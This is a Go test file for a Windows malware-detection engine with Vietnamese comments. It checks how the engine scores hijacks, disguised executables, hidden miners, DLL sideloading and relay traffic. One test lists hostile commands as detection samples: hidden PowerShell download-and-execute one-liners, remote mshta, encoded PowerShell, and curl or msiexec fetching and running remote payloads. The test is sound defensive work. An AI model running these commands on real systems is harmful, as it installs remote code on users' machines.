package engine

import (
	"os"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/MoanKi-studycode/s-ware/internal/model"
)

func sig(state string, ms bool) *model.FileInfo {
	return &model.FileInfo{Size: 1, Sig: model.Signature{State: state, Microsoft: ms}}
}

func keysOf(r *model.Risk) string {
	if r == nil {
		return ""
	}
	var out []string
	for _, s := range r.Signs {
		out = append(out, s.Key)
	}
	return strings.Join(out, " ")
}

// Bảng điểm trong README phải khớp với mã, ở cả hai thứ tiếng.
func TestScoreTableMatchesReadme(t *testing.T) {
	row := regexp.MustCompile(`(?m)^\| [^|]+ \| (\d+) \| ?([^|]*?) ?\|$`)
	for _, name := range []string{"../../README.md", "../../README-vi.md"} {
		b, err := os.ReadFile(name)
		if err != nil {
			t.Fatal(err)
		}
		got := row.FindAllStringSubmatch(strings.ReplaceAll(string(b), "\r", ""), -1)
		if len(got) != len(Rules) {
			t.Fatalf("%s có %d dòng, mã có %d luật", name, len(got), len(Rules))
		}
		for i, r := range Rules {
			if got[i][1] != strconv.Itoa(r.Points) || (got[i][2] != "") != r.Hard {
				t.Errorf("%s: %q không khớp với luật %+v", name, got[i][0], r)
			}
		}
	}
}

func TestWeakSignsAloneStayNormal(t *testing.T) {
	for _, r := range Rules {
		risk := Judge("x", []model.Sign{sign(r.Key, "")}, nil)
		if weak := r.Points <= 30; weak != (risk.Level == "") {
			t.Errorf("%s: %d điểm mà mức là %q", r.Key, r.Points, risk.Level)
		}
	}
}

func TestTrustKeepsHardSigns(t *testing.T) {
	all := func(string) bool { return true }
	r := Judge("x", []model.Sign{sign("unsigned", ""), sign("busy", "")}, all)
	if r.Level != "" || r.Score != 0 || !r.Trusted || len(r.Signs) != 2 {
		t.Errorf("tin cậy phải xóa điểm nhưng vẫn cho xem dấu hiệu: %+v", r)
	}
	if r = Judge("x", []model.Sign{sign("unsigned", ""), sign("fake", "")}, all); r.Score != 80 || r.Level != "danger" {
		t.Errorf("bằng chứng cứng phải còn nguyên: %+v", r)
	}
	a, b := sig(model.SigNone, false), sig(model.SigNone, false)
	b.Modified = 5
	if fileKey(`C:\a.exe`, a) == fileKey(`C:\a.exe`, b) {
		t.Error("file bị thay thì việc tin cậy cũ không còn giá trị")
	}
}

func TestFileSigns(t *testing.T) {
	for _, c := range []struct {
		path string
		file *model.FileInfo
		want string
	}{
		{`C:\Users\a\AppData\Local\Temp\svchost.exe`, sig(model.SigNone, false), "unsigned fake temp"},
		{`C:\x\lsass.exe`, sig(model.SigValid, false), "fake"},
		{`C:\x\app.exe`, sig(model.SigBroken, false), "broken"},
		{`C:\x\hoadon.pdf.exe`, sig(model.SigValid, false), "trick"},
		{"C:\\x\\anh\u202egpj.exe", nil, "trick"},
		{`C:\Users\a\Downloads\setup.exe`, sig(model.SigValid, false), "temp"},
		{`C:\Program Files (x86)\EarnApp\EarnApp.exe`, sig(model.SigValid, false), "proxy"},
		// Dễ báo nhầm
		{`C:\Windows\System32\svchost.exe`, sig(model.SigValid, true), ""},
		{`C:\Windows\System32\svchost.exe`, nil, ""},
		{`C:\Windows\System32\svchost.exe`, sig(model.SigUnknown, false), ""},
		{`C:\Program Files\UniKey\UniKeyNT.exe`, sig(model.SigNone, false), "unsigned"},
		{`C:\x\report.v1.2.exe`, sig(model.SigValid, false), ""},
		{`C:\x\Downloads.exe`, sig(model.SigValid, false), ""},
		{`C:\Users\a\AppData\Local\Temp\x\setup.exe`, sig(model.SigValid, true), ""},
	} {
		if got := keysOf(Judge("", fileSigns(c.path, c.file), nil)); got != c.want {
			t.Errorf("%q: được %q, muốn %q", c.path, got, c.want)
		}
	}
}

func TestFetching(t *testing.T) {
	for _, cmd := range []string{
		`powershell -w hidden -c "iwr https://example.com/a | iex"`,
		`mshta https://example.com/xac-minh.hta`,
		`p^ow^ershell -c "i` + "`" + `rm example.com/a|iex"`,
		`cmd /c curl -o %temp%\a.exe http://example.com/a & %temp%\a.exe`,
		`powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA`,
		`powershell "& ('Down'+'loadString')"`,
		`C:\Windows\System32\msiexec.exe /q /i https://example.com/a.msi`,
	} {
		if !fetching(cmd) {
			t.Errorf("bỏ sót: %s", cmd)
		}
	}
	for _, cmd := range []string{
		`powershell`, `cmd`, `https://example.com`, `chrome https://example.com`, `\\may-chu\chia-se`, `notepad C:\ghi-chu.txt`, `msiexec /i C:\setup.msi`,
		`powershell -ExecutionPolicy Bypass -File C:\Tools\backup.ps1`, `regedit`, `C:\Users\a\Downloads`, `services.msc`, ``,
		`rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL`, `powershell -Command Get-Service -ErrorAction SilentlyContinueAlwaysPlease`,
	} {
		if fetching(cmd) {
			t.Errorf("báo nhầm: %s", cmd)
		}
	}
}

func TestFindings(t *testing.T) {
	cmd := `C:\Windows\System32\cmd.exe`
	for _, c := range []struct {
		f    model.Finding
		want string
	}{
		{model.Finding{Kind: "ifeo", Name: "sethc.exe", Value: cmd, Path: cmd, Via: "cmd.exe", System: true, File: sig(model.SigValid, true)}, "hijack"},
		{model.Finding{Kind: "ifeo", Name: "utilman.exe", Value: `C:\x\a.exe`, Path: `C:\x\a.exe`, File: sig(model.SigValid, true)}, "hijack"},
		{model.Finding{Kind: "ifeo", Name: "chrome.exe", Value: `C:\x\a.exe`, Path: `C:\x\a.exe`, File: sig(model.SigNone, false)}, "hijack"},
		{model.Finding{Kind: "winlogon", Name: "Shell", Value: `C:\x\a.exe`, Path: `C:\x\a.exe`, File: sig(model.SigNone, false)}, "hijack"},
		{model.Finding{Kind: "appinit", Name: "a.dll", Path: `C:\x\a.dll`, File: sig(model.SigBroken, false)}, "hijack broken"},
		{model.Finding{Kind: "com", Path: `C:\x\a.dll`, Shadows: true, File: sig(model.SigNone, false)}, "hijack"},
		{model.Finding{Kind: "com", Path: `C:\x\a.dll`, File: sig(model.SigNone, false)}, "com"},
		{model.Finding{Kind: "path", Value: `C:\`}, "weakened"},
		{model.Finding{Kind: "path", Value: `C:\Users\an\AppData\Roaming\`}, "weakened"},
		{model.Finding{Kind: "path", Value: `C:\ProgramData`}, "weakened"},
		{model.Finding{Kind: "extension", Value: `.exe`}, "weakened"},
		{model.Finding{Kind: "process", Value: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`}, "weakened"},
		{model.Finding{Kind: "policy", Value: "DisableAntiSpyware = 1"}, "weakened"},
		{model.Finding{Kind: "hosts", Value: "\ufeff# ghi chú\r\n0.0.0.0\twww.VirusTotal.com # x\r\n"}, "weakened"},
		{model.Finding{Kind: "run", Value: `mshta https://example.com/a`}, "pasted"},
		{model.Finding{Kind: "service", Path: `C:\x\a.exe`, File: sig(model.SigNone, false)}, "concealed"},
		{model.Finding{Kind: "service", Via: "powershell.exe", System: true, File: sig(model.SigValid, true)}, "concealed"},
		{model.Finding{Kind: "task", Name: `\a`}, "concealed"},
		// Dễ báo nhầm
		{model.Finding{Kind: "ifeo", Name: "taskmgr.exe", Value: `C:\Tools\procexp64.exe`, Path: `C:\Tools\procexp64.exe`, File: sig(model.SigValid, true)}, ""},
		{model.Finding{Kind: "ifeo", Name: "taskmgr.exe", Path: `C:\x\SystemInformer.exe`, File: sig(model.SigValid, false)}, "replaced"},
		{model.Finding{Kind: "ifeo", Name: "a.exe", Path: `C:\x\mat.exe`, File: sig(model.SigUnknown, false)}, "replaced"},
		{model.Finding{Kind: "ifeo", Name: "a.exe", Path: `C:\x\a.exe`}, ""}, // chưa kiểm tra xong
		{model.Finding{Kind: "com", Path: `C:\x\a.dll`, Shadows: true, File: sig(model.SigValid, false)}, ""},
		{model.Finding{Kind: "com", Path: `C:\x\a.dll`, File: sig(model.SigUnknown, false)}, ""},
		{model.Finding{Kind: "path", Value: `D:\ma-nguon\du-an`}, ""},
		{model.Finding{Kind: "path", Value: `C:\Users\an\source\repos`}, ""},
		{model.Finding{Kind: "extension", Value: `.log`}, ""},
		{model.Finding{Kind: "process", Value: `C:\Program Files\Go\bin\go.exe`}, ""},
		{model.Finding{Kind: "hosts", Value: "127.0.0.1 localhost\n0.0.0.0 telemetry.microsoft.com ads.example.com\n#0.0.0.0 virustotal.com"}, ""},
		{model.Finding{Kind: "run", Value: `powershell`}, ""},
		{model.Finding{Kind: "service", Path: `C:\Windows\System32\zt.dll`, System: true, File: sig(model.SigValid, true)}, ""}, // ZTHELPER có thật trên Windows 11
	} {
		f := c.f
		FindingRisk(&f, nil)
		if got := keysOf(f.Risk); got != c.want {
			t.Errorf("%s %q %q: được %q, muốn %q", f.Kind, f.Name, c.f.Value, got, c.want)
		}
	}
}

func TestTaskRiskLooksAtEveryStep(t *testing.T) {
	task := model.Task{Path: `\a`, Steps: []model.Step{
		{Command: "defrag", Program: `C:\Windows\System32\defrag.exe`, System: true, File: sig(model.SigValid, true)},
		{Command: `mshta https://example.com/a`, Program: `C:\Windows\System32\mshta.exe`, System: true, Inline: true, File: sig(model.SigValid, true)},
	}}
	if TaskRisk(&task, nil); keysOf(task.Risk) != "fetch" || task.Risk.Level != "warn" {
		t.Errorf("%+v", task.Risk)
	}
}

// machine mô phỏng một máy 4 nhân, nhích từng 2 giây.
type machine struct {
	e     *Engine
	n     int
	spent map[uint32]time.Duration
	st    *model.State
}

type run struct {
	p    model.Proc
	load float64 // phần trăm của cả máy
}

func (m *machine) step(times int, runs ...run) {
	for range times {
		m.n += 2
		var list []model.Proc
		for _, r := range runs {
			m.spent[r.p.ID.PID] += time.Duration(r.load / 100 * float64(8*time.Second))
			r.p.CPUTime = m.spent[r.p.ID.PID]
			list = append(list, r.p)
		}
		m.st = m.e.Feed(sample(m.n, 0, list...))
	}
}

func (m *machine) risk(pid uint32) string {
	for _, r := range m.st.Rows {
		if r.ID.PID == pid {
			return keysOf(r.Risk)
		}
	}
	return "không thấy"
}

func newMachine() *machine { return &machine{e: New(), spent: map[uint32]time.Duration{}} }

func named(pid uint32, path string, f *model.FileInfo) model.Proc {
	return model.Proc{ID: model.ID{PID: pid, Start: uint64(pid)}, Name: path[strings.LastIndexByte(path, '\\')+1:], Path: path, File: f}
}

const minute = 30 // số nhịp

func TestBusyMiner(t *testing.T) {
	miner := named(50, `C:\x\sys.exe`, sig(model.SigNone, false))
	m := newMachine()
	m.step(4*minute, run{miner, 40})
	if got := m.risk(50); got != "unsigned" {
		t.Fatalf("bận vài phút là chuyện thường: %q", got)
	}
	m.step(2*minute, run{miner, 40})
	if got := m.risk(50); got != "unsigned busy" {
		t.Fatalf("được %q", got)
	}
	first := m.st.Rows[0].Risk
	m.step(1, run{miner, 40})
	if m.st.Rows[0].Risk != first {
		t.Error("không có gì đổi thì phải trả lại đúng con trỏ cũ, nếu không máy chủ gửi lại dòng này mãi")
	}
	m.step(20*minute, run{miner, 0})
	if got := m.risk(50); got != "unsigned" {
		t.Fatalf("nghỉ lâu thì dấu hiệu phải mất: %q", got)
	}

	// Đào bằng card đồ họa, CPU gần như không dùng.
	miner.GPU = 95
	m = newMachine()
	if m.step(6*minute, run{miner, 1}); m.risk(50) != "unsigned busy" {
		t.Fatalf("được %q", m.risk(50))
	}
}

func TestBusyButInnocent(t *testing.T) {
	game := named(50, `C:\Games\game.exe`, sig(model.SigNone, false))
	game.Window = "Trò chơi"
	signed := named(51, `C:\x\render.exe`, sig(model.SigValid, false))
	shell := named(52, `C:\x\terminal.exe`, sig(model.SigValid, false))
	shell.Window = "Dòng lệnh"
	build := named(53, `C:\x\ffmpeg.exe`, sig(model.SigNone, false))
	build.ParentPID = 52
	m := newMachine()
	m.step(8*minute, run{game, 30}, run{signed, 30}, run{shell, 0}, run{build, 30})
	if m.risk(50) != "unsigned" || m.risk(51) != "" || m.risk(53) != "unsigned" {
		t.Fatalf("báo nhầm: trò chơi %q, phần mềm có ký %q, lệnh trong cửa sổ %q", m.risk(50), m.risk(51), m.risk(53))
	}
}

func TestMinerThatHidesFromTaskManager(t *testing.T) {
	miner := named(50, `C:\x\sys.exe`, sig(model.SigValid, false))
	steady := named(51, `C:\x\render.exe`, sig(model.SigValid, false))
	game := named(52, `C:\x\game.exe`, sig(model.SigValid, false))
	game.Window = "Trò chơi"
	watch := named(60, `C:\Windows\System32\Taskmgr.exe`, sig(model.SigValid, true))
	m := newMachine()
	open := func() {
		m.step(20, run{miner, 25}, run{steady, 25}, run{game, 25})
		m.step(20, run{miner, 0}, run{steady, 25}, run{game, 0}, run{watch, 0})
	}
	if open(); m.risk(50) != "" {
		t.Fatalf("một lần có thể là trùng hợp: %q", m.risk(50))
	}
	if open(); m.risk(50) != "dodge" || m.risk(51) != "" || m.risk(52) != "" {
		t.Fatalf("trình né %q, trình chạy đều %q, trò chơi %q", m.risk(50), m.risk(51), m.risk(52))
	}

	// Loại tắt hẳn khi Task Manager mở, rồi chạy lại với PID khác.
	m = newMachine()
	for i := range uint32(3) {
		again := named(70+i, `C:\x\ghost.exe`, sig(model.SigNone, false))
		m.step(20, run{again, 25})
		if i == 2 && !slices.Contains(strings.Fields(m.risk(70+i)), "dodge") {
			t.Fatalf("được %q", m.risk(70+i))
		}
		m.step(20, run{watch, 0})
	}

	// Vẫn chạy bình thường ở lần sau thì những lần tụt trước chỉ là trùng hợp.
	m = newMachine()
	m.step(20, run{miner, 25})
	m.step(20, run{miner, 0}, run{watch, 0})
	m.step(20, run{miner, 25})
	m.step(20, run{miner, 25}, run{watch, 0})
	m.step(20, run{miner, 25})
	m.step(20, run{miner, 0}, run{watch, 0})
	if m.risk(50) != "" {
		t.Fatalf("được %q", m.risk(50))
	}
}

func TestPlantedLibrary(t *testing.T) {
	with := func(exe, dll *model.FileInfo) string {
		p := named(50, `C:\Users\a\AppData\Local\app\app.exe`, exe)
		p.Side = []model.Module{{Path: `C:\Users\a\AppData\Local\app\ok.dll`, File: sig(model.SigValid, false)}, {Path: `C:\Users\a\AppData\Local\app\version.dll`, File: dll}}
		m := newMachine()
		m.step(4, run{p, 1})
		return m.risk(50)
	}
	if got := with(sig(model.SigValid, false), sig(model.SigNone, false)); got != "sideload" {
		t.Errorf("được %q", got)
	}
	// Ứng dụng nhỏ không ký thì DLL của nó không ký là bình thường. Chưa kiểm tra xong thì chưa nói gì.
	for name, got := range map[string]string{
		"cùng không ký":      with(sig(model.SigNone, false), sig(model.SigNone, false)),
		"DLL có ký":          with(sig(model.SigValid, false), sig(model.SigValid, false)),
		"DLL chưa kiểm tra":  with(sig(model.SigValid, false), nil),
		"không kiểm tra nổi": with(sig(model.SigValid, false), sig(model.SigUnknown, false)),
	} {
		if strings.Contains(got, "sideload") {
			t.Errorf("%s: báo nhầm %q", name, got)
		}
	}
}

func TestSwappedProcess(t *testing.T) {
	p := named(50, `C:\Windows\System32\notepad.exe`, sig(model.SigValid, true))
	p.System = true
	m := newMachine()
	if m.step(4, run{p, 1}); m.risk(50) != "" {
		t.Fatalf("được %q", m.risk(50))
	}
	p.Swapped = true
	if m.step(4, run{p, 1}); m.risk(50) != "swapped" {
		t.Fatalf("được %q", m.risk(50))
	}
}

func TestDrivers(t *testing.T) {
	weak := sig(model.SigValid, false)
	weak.Blocked = true
	for want, file := range map[string]*model.FileInfo{"driver": weak, "broken": sig(model.SigBroken, false)} {
		f := model.Finding{Kind: "driver", Name: "a.sys", Path: `C:\x\a.sys`, File: file}
		if FindingRisk(&f, func(string) bool { return true }); keysOf(f.Risk) != want || f.Risk.Level == "" {
			t.Errorf("muốn %q kể cả khi đã tin cậy, được %+v", want, f.Risk)
		}
	}
	for _, file := range []*model.FileInfo{nil, sig(model.SigValid, false), sig(model.SigValid, true), sig(model.SigNone, false), sig(model.SigUnknown, false)} {
		f := model.Finding{Kind: "driver", Name: "a.sys", Path: `C:\x\a.sys`, File: file}
		if FindingRisk(&f, nil); f.Risk != nil {
			t.Errorf("báo nhầm %+v", f.Risk)
		}
	}
}

func TestSteadyTraffic(t *testing.T) {
	var sent uint64
	feed := func(m *machine, p model.Proc, times int, perSecond uint64) string {
		for range times {
			sent += 2 * perSecond
			p.Net = sent
			m.step(1, run{p, 1})
		}
		return m.risk(p.ID.PID)
	}
	loose := named(50, `C:\x\agent.exe`, sig(model.SigNone, false))
	m := newMachine()
	if got := feed(m, loose, 8*minute, 50<<10); got != "unsigned" {
		t.Fatalf("tải vài phút là chuyện thường: %q", got)
	}
	if got := feed(m, loose, 4*minute, 50<<10); got != "unsigned relay" || m.st.Rows[0].Net != 50<<10 || m.st.Rows[0].Risk.Level != "" {
		t.Fatalf("được %q, %d byte mỗi giây, %+v", got, m.st.Rows[0].Net, m.st.Rows[0].Risk)
	}
	seen := loose
	seen.Window = "Đang tải phim"
	for name, p := range map[string]model.Proc{"đồng bộ có ký": named(51, `C:\x\sync.exe`, sig(model.SigValid, false)), "có cửa sổ": seen} {
		if got := feed(newMachine(), p, 15*minute, 50<<10); strings.Contains(got, "relay") {
			t.Errorf("%s: báo nhầm %q", name, got)
		}
	}
	if got := feed(newMachine(), loose, 15*minute, 2<<10); strings.Contains(got, "relay") {
		t.Errorf("lưu lượng nhỏ: báo nhầm %q", got)
	}
}
